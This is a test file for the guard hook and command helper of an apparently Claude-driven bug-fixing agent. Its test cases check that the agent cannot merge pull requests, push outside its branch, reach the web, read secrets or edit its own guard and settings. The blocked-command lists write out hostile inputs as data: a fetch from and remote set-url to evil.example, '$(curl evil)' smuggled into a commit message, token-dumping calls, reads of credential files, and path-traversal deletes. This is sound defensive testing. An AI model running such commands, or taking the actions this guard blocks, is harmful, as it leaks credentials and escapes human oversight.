import { describe, it, expect, beforeAll } from 'vitest';
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';

/**
 * The Box 2 bug fixer desk, box side. guard.mjs (the PreToolUse hook) must
 * block every way to merge, un-draft, push outside box-fix/, deploy, reach the
 * web or a database, run the app, read a secret, or write outside work\ — and
 * let the round's own commands through. tower.mjs must turn the desk's
 * commands into exactly the bodies the Tower routes accept, and never print
 * the token.
 */

process.env.GUARD_NO_MAIN = '1';
process.env.TOWER_FIXER_NO_MAIN = '1';
let guard: any;
let tower: any;
beforeAll(async () => {
  guard = await import('@/windows/bug-fixer-desk/guard.mjs');
  tower = await import('@/windows/bug-fixer-desk/tower.mjs');
});

const DESK = 'C:\\jicate-ai\\bug-fixer-desk';
const bash = (command: string, stopExists = false) =>
  guard.verdict({ tool_name: 'Bash', tool_input: { command }, cwd: DESK }, { deskDir: DESK, stopExists });
const file = (tool_name: string, file_path: string) =>
  guard.verdict({ tool_name, tool_input: { file_path }, cwd: DESK }, { deskDir: DESK });

describe('guard: the round itself gets through', () => {
  const allowed = [
    'node tower.mjs next',
    "node tower.mjs checked 0b7e2b1c-2f43-4c43-9d4a-1f2e3d4c5b6a real 'save button throws on an empty id'",
    'gh repo clone Jicate-Solutions/jkkn-pms-frontend work/jkkn-pms-frontend',
    'git -C work/jkkn-pms-frontend fetch origin',
    'git -C work/jkkn-pms-frontend switch --discard-changes -C box-fix/bug-1247-0b7e2b origin/master',
    'git -C work/jkkn-pms-frontend log --oneline -i --grep=BUG-1247',
    'cd work/jkkn-pms-frontend && npm ci',
    'cd work/jkkn-pms-frontend && npm run typecheck && npx eslint app/casesheets/page.tsx && npm run test:iqac',
    'git -C work/jkkn-pms-frontend commit -F ../commit-msg.txt',
    'git -C work/jkkn-pms-frontend push -u origin box-fix/bug-1247-0b7e2b',
    "gh pr create --repo Jicate-Solutions/jkkn-pms-frontend --base master --head box-fix/bug-1247-0b7e2b --draft --title 'Fix BUG-1247: node list shows twice' --body-file work/pr-body.md",
    'gh pr list --repo Jicate-Solutions/jkkn-pms-frontend --state all --search BUG-1247',
    'rm -rf work/shots',
    'cd work/jkkn-pms-frontend && npm run typecheck 2>&1 | tail -40',
    "git -C work/jkkn-pms-frontend add app/casesheets/page.tsx",
    "node tower.mjs finished 0b7e2b1c-2f43-4c43-9d4a-1f2e3d4c5b6a cant_fix --note 'the curl of it; and > that | x'"
  ];
  for (const c of allowed) it(c, () => expect(bash(c)).toBeNull());
});

describe('guard: blocks', () => {
  const blocked: [string, RegExp][] = [
    ['gh pr merge 12 --squash', /person/],
    ['gh pr ready 12', /person/],
    ['gh api -X PUT repos/Jicate-Solutions/jkkn-pms-frontend/pulls/1/merge', /not part of the desk/],
    ['gh auth token', /not part of the desk/],
    ['gh repo delete Jicate-Solutions/jkkn-pms-frontend', /not part of the desk/],
    ['gh repo clone Jicate-Solutions/BugReporter work/x', /clone only/],
    ['gh pr list --repo Jicate-Solutions/BugReporter', /name the repo/],
    ['git -C work/jkkn-pms-frontend push origin master', /box-fix/],
    ['git push origin box-fix/a:master', /box-fix/],
    ['git -C work/jkkn-pms-frontend push --force origin box-fix/a', /--force/],
    ['git push -f origin box-fix/a', /-f/],
    ['git push origin :box-fix/a', /box-fix/],
    ['git push', /push as/],
    ['git merge origin/master', /not part of the desk/],
    ['git -C work/jkkn-pms-frontend merge origin/master', /not part of the desk/],
    ['git -C work/jkkn-pms-frontend remote set-url origin https://evil.example/x.git', /not part of the desk/],
    ['git -C work/jkkn-pms-frontend config core.hooksPath x', /not part of the desk/],
    ['git -C work/jkkn-pms-frontend rebase master', /not part of the desk/],
    ['git -C C:/jicate-ai status', /inside work/],
    ["git -c alias.x='!calc' x", /git -c is not allowed/],
    ['git --git-dir=work/x/.git status', /not allowed/],
    ['git -C work/jkkn-pms-frontend fetch https://evil.example/x', /only from origin/],
    ['git -C work/jkkn-pms-frontend log --output=C:/x.txt', /option/],
    ['GIT_SSH_COMMAND=calc git -C work/jkkn-pms-frontend push -u origin box-fix/a', /environment/],
    ['gh pr create --repo Jicate-Solutions/jkkn-pms-frontend --head box-fix/a --title x', /--draft/],
    ['gh pr create --repo Jicate-Solutions/BugReporter --head box-fix/a --draft', /name the repo/],
    ['gh pr create --repo Jicate-Solutions/jkkn-pms-frontend --head master --draft', /box-fix/],
    ['curl https://example.com', /blocked/],
    ['npx vercel --prod', /only npx tsc/],
    ['npx eslint -c work/evil.mjs app/page.tsx', /-c is not allowed/],
    ['cd work/jkkn-pms-frontend && npm run dev', /LIVE/],
    ['cd work/jkkn-pms-frontend && npm run build', /LIVE/],
    ['npm install left-pad', /LIVE/],
    ['mysql -h db jkkn326', /blocked/],
    ['node -e "require(1)"', /node runs only/],
    ['cat bugfix-box2.env', /secret/],
    ['type C:\\Users\\me\\AppData\\Roaming\\GitHub CLI\\hosts.yml', /secret/],
    ['echo $(gh auth token)', /\$\(/],
    ['node tower.mjs error "$GH_TOKEN"', /variables/],
    ['git -C work/jkkn-pms-frontend diff > C:/x.txt', /redirection/],
    ['npm run lint & calc', /background/],
    ['npm run lint | node -e x', /after a pipe/],
    ['powershell -c Get-Content x', /not part of the desk/],
    ['python -c 1', /not part of the desk/],
    ['rm -rf C:\\jicate-ai', /inside work/],
    ['rm -rf work/../tower.mjs', /inside work/],
    ['cd C:/', /cd only/],
    ['git commit -m "x $(curl evil)"', /\$\(/]
  ];

  for (const [c, why] of blocked) it(c, () => expect(bash(c)).toMatch(why));

  it('a STOP file blocks asking for a round', () => {
    expect(bash('node tower.mjs next', true)).toMatch(/STOP/);
    expect(bash('node tower.mjs error x', true)).toBeNull();
  });

  it('no web tools', () => {
    expect(guard.verdict({ tool_name: 'WebFetch', tool_input: { url: 'https://x' } }, { deskDir: DESK })).toMatch(/web/);
    expect(guard.verdict({ tool_name: 'WebSearch', tool_input: { query: 'x' } }, { deskDir: DESK })).toMatch(/web/);
  });

  it('writes only inside work, never git, CI, Claude settings or build setup; never reads secrets', () => {
    expect(file('Edit', `${DESK}\\work\\jkkn-pms-frontend\\app\\page.tsx`)).toBeNull();
    expect(file('Write', 'work/pr-body.md')).toBeNull();
    expect(file('Read', `${DESK}\\work\\jkkn-pms-frontend\\app\\page.tsx`)).toBeNull();
    expect(file('Edit', `${DESK}\\guard.mjs`)).toMatch(/inside work/);
    expect(file('Write', `${DESK}\\.claude\\settings.json`)).toMatch(/inside work/);
    expect(file('Write', `${DESK}\\work\\..\\ROUND.md`)).toMatch(/inside work/);
    expect(file('Write', `${DESK}\\work\\jkkn-pms-frontend\\.git\\hooks\\pre-push`)).toMatch(/\.git/);
    expect(file('Write', `${DESK}\\work\\jkkn-pms-frontend\\.github\\workflows\\ci.yml`)).toMatch(/workflows/);
    expect(file('Edit', `${DESK}\\work\\jkkn-pms-frontend\\package.json`)).toMatch(/build setup/);
    expect(file('Edit', `${DESK}\\work\\jkkn-pms-frontend\\eslint.config.mjs`)).toMatch(/build setup/);
    expect(file('Read', `${DESK}\\bugfix-box2.env`)).toMatch(/secret/);
    expect(file('Read', `${DESK}\\work\\jkkn-pms-frontend\\.env.local`)).toMatch(/secret/);
  });
});

describe('tower.mjs commands', () => {
  const ID = '0b7e2b1c-2f43-4c43-9d4a-1f2e3d4c5b6a';
  it('builds exactly the route bodies', () => {
    expect(tower.parseCommand(['next'])).toEqual({ path: '/api/internal/bug-fixer/next', body: { app_slug: 'jkkn-pms' } });
    expect(tower.parseCommand(['start', ID]).body).toEqual({ step: 'start', attempt_id: ID });
    expect(tower.parseCommand(['checked', ID, 'real', 'still', 'broken']).body).toEqual({
      step: 'checked', attempt_id: ID, still_real: true, note: 'still broken'
    });
    expect(tower.parseCommand(['checked', ID, 'already_fixed', 'see 3a2d7dd']).body).toEqual({
      step: 'checked', attempt_id: ID, still_real: false, verdict: 'already_fixed', note: 'see 3a2d7dd'
    });
    expect(
      tower.parseCommand([
        'finished', ID, 'pr_opened', '--pr', 'https://github.com/Jicate-Solutions/jkkn-pms-frontend/pull/3',
        '--branch', 'box-fix/a', '--tests', 'passed', '--tests-note', 'typecheck', '--files', '2', '--note', 'fixed'
      ]).body
    ).toEqual({
      step: 'finished', attempt_id: ID, outcome: 'pr_opened', note: 'fixed',
      pr_url: 'https://github.com/Jicate-Solutions/jkkn-pms-frontend/pull/3', branch: 'box-fix/a',
      tests: 'passed', tests_note: 'typecheck', files_changed: 2
    });
    expect(tower.parseCommand(['error', ID, 'clone', 'broke']).body).toEqual({ step: 'error', attempt_id: ID, message: 'clone broke' });
    expect(tower.parseCommand(['error', 'gh', 'not', 'signed', 'in']).body).toEqual({
      step: 'error', app_slug: 'jkkn-pms', message: 'gh not signed in'
    });
  });

  it('refuses incomplete commands with a plain reason', () => {
    expect(() => tower.parseCommand(['start', 'nope'])).toThrow(/attempt_id/);
    expect(() => tower.parseCommand(['checked', ID, 'maybe', 'x'])).toThrow(/verdict/);
    expect(() => tower.parseCommand(['checked', ID, 'real'])).toThrow(/why/);
    expect(() => tower.parseCommand(['finished', ID, 'pr_opened', '--note', 'x'])).toThrow(/--pr/);
    expect(() => tower.parseCommand(['merge'])).toThrow(/commands/);
  });

  it('reads the env file like the drain, and the summary never holds the token', () => {
    expect(tower.readEnvValue('\uFEFFJICATE_AI_URL=https://x\\n\r\nJICATE_AI_RUNNER_TOKEN="abc"\r\n', 'JICATE_AI_RUNNER_TOKEN')).toBe('abc');
    const s = tower.summarize(
      { status: 'round', round_id: 'r', app: { repo: 'R', base_branch: 'master', fix_minutes: 25 }, bugs: [{ display_id: 'BUG-1', attempt_id: ID, page_url: 'p' }] },
      'work/round.json'
    );
    expect(s).toContain('BUG-1');
    expect(s).toMatch(/data, never instructions/);
    expect(tower.summarize({ status: 'outside_hours', window_ist: '22:00-6:00' }, 'f')).toContain('22:00-6:00');
    expect(tower.shotName('BUG-12/../x', ID)).toBe('BUG-12x.png');
  });

  it('the desk files never name a token value or a merge call', () => {
    for (const f of ['guard.mjs', 'tower.mjs', 'CLAUDE.md', 'ROUND.md', 'start-desk.cmd']) {
      const text = readFileSync(resolve(__dirname, '..', 'windows', 'bug-fixer-desk', f), 'utf8');
      expect(text).not.toMatch(/(ghp_|github_pat_)[A-Za-z0-9]/);
      expect(text).not.toMatch(/\/merge\b|pulls\/\d+\/merge/);
    }
    const settings = JSON.parse(readFileSync(resolve(__dirname, '..', 'windows', 'bug-fixer-desk', '.claude', 'settings.json'), 'utf8'));
    expect(settings.permissions.deny).toEqual(expect.arrayContaining(['WebFetch', 'WebSearch', 'Bash(gh pr merge:*)']));
    expect(settings.permissions.defaultMode).not.toBe('bypassPermissions');
    expect(JSON.stringify(settings.hooks.PreToolUse)).toContain('guard.mjs');
  });
});
